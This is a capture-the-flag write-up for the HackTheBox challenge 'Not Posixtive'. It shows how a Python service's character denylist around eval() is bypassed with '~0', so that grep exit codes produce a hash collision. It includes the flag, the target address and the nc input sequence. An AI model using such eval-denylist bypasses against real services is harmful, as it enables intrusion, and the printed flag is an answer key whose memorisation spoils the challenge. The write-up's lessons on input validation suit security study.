# WRITEUP — HTB "Not Posixtive"

**Challenge:** Not Posixtive  
**Category:** Misc / Coding  
**Difficulty:** Easy (4.8/25, 260 XP)  
**Target:** `154.57.164.78:33046` (TCP)  
**Status:** SOLVED  
**Flag:** `HTB{ret_n3gativ3s_Ar3_b4d_P0SIX_kn3w!}`  

---

## 1. Challenge overview

The service is a menu-driven Python program (`server.py`). The player sets:
1. `mode` — an arithmetic operand (`eval`-ed)
2. `bin` — a binary name (≤4 chars, `[a-zA-Z.]`)
3. `args` — a comma pair `(arg1, arg2)` (≤13 chars each, `[a-zA-Z.]`)
4. `switches` — a comma pair `(switch1, switch2)` (≤13 chars each, `[a-zA-Z.]`)
5. `check_win` — runs the two subprocess calls and checks the win condition

`execute(bin, switch, compl, mode)` runs:
```python
subprocess.run([bin, switch, compl], timeout=2, capture_output=True)
```
and returns `(returncode * mode, stdout[:2])`.

`check_win(debug)` requires:
```python
debug[0] != debug[1]
str(debug[0]) != str(debug[1])
hash(debug[0]) == hash(debug[1])
isinstance(debug[0], type(debug[1]))
```

For integers this is satisfied only by `(-1, -2)`: `hash(-1) == hash(-2) == -2`, `-1 != -2`, `str(-1) != str(-2)`, both `int`.

`z = returncode * mode`. With `mode = 1`, we'd need returncodes `-1` (SIGHUP) and `-2` (SIGINT). That was the original, blocked path.

---

## 2. Why the signal path is blocked

Probed binaries on target: `sh`, `bash`, `dash`, `true`, `tty`, `ls`, `cat`, `test`, `expr`, `echo`, `id`, `date`, `pwd` all return normal nonzero exit codes (mapped to `:(` by `execute()`). `kill` and `ps` are **not installed**, so we cannot send signals to a child process. There is no controlling terminal (PTY) over the raw TCP connection, so SIGHUP/SIGINT are not delivered naturally. `timeout=2` in `execute()` means any signal must arrive within 2 seconds.

Result: the `mode = 1`, returncodes `{-1, -2}` path is infeasible.

---

## 3. The bypass: negative `mode` via `~`

`check_operands(mode)`:
```python
def check_operands(s):
    if len(s) > 2: return False
    for c in "+-*/%=xob":
        if c in s: return False
    return eval(s)   # <-- evaluates whatever remains
```

The denylist bans `-` but **not `~`** (bitwise NOT). `eval("~0") == -1`, and `~0` is 2 chars with no banned operators → valid input.

So `mode = -1` passes validation. Then:
```
z = returncode * mode = -returncode
```
To get `z = {-1, -2}` we need returncodes `{1, 2}` — ordinary exit codes, no signals required.

`grep` is the ideal binary:
- rc 0: pattern found
- rc 1: pattern not found
- rc 2: error (e.g. missing file)

Target cwd is `/c` and `flag.txt` exists there (read by `check_win()`), so:
- slot0: `grep zzzz flag.txt` → pattern `zzzz` not in `flag.txt` → **rc 1** → `z1 = -1 × 1 = -1`
- slot1: `grep x y` → file `y` does not exist → **rc 2** → `z2 = -1 × 2 = -2`

---

## 4. Winning tuple

| Menu | Value | `eval`/result | Subprocess | rc | z = rc × mode |
|------|-------|---------------|------------|----|---------------|
| 1 mode | `~0` | `-1` | — | — | `-1` |
| 2 bin | `grep` | — | `grep zzzz flag.txt` | 1 | `-1` |
| 3 args | `flag.txt,y` | — | `grep x y` | 2 | `-2` |
| 4 switches | `zzzz,x` | — | — | — | — |
| 5 check | — | — | — | — | WIN |

Verification:
- `debug = (-1, -2)`
- `-1 != -2` ✓
- `str(-1) != str("-2")` ✓ (`"-1"` vs `"-2"`)
- `hash(-1) == hash(-2)` ✓ (both `-2`)
- `isinstance(-1, type(-2))` → `isinstance(-1, int)` ✓

`check_win()` returns `True` and prints `flag.txt` contents.

---

## 5. Manual exploitation

```bash
nc 154.57.164.78 33046

# 1. Set mode
1
~0

# 2. Set binary
2
grep

# 3. Set arguments (arg1=flag.txt, arg2=y)
3
flag.txt,y

# 4. Set switches (switch1=zzzz, switch2=x)
4
zzzz,x

# 5. Trigger check_win
5
# -> HTB{ret_n3gativ3s_Ar3_b4d_P0SIX_kn3w!}
```

---

## 6. Automated solver (POC)

See `POC.md`. The driver connects over raw TCP, waits for each menu prompt, sends options 1→5 with the winning values, and extracts `HTB{...}` from the option-5 response.

---

## 7. Key takeaways

1. **Denylists are fragile.** Blacklisting `-` but not `~` left a unary-operator escape hatch that `eval()` happily accepts.
2. **Re-examine "impossible" constraints.** Signal deaths looked required, but a negative `mode` converted the problem to trivial exit codes `{1, 2}`.
3. **`grep` is a reliable rc oracle.** rc 0/1/2 are deterministic and fast — ideal for precision returncode targeting.
4. **Always validate the computed value, not just the input characters.** A value check (`mode > 0`) would have closed this bypass entirely.
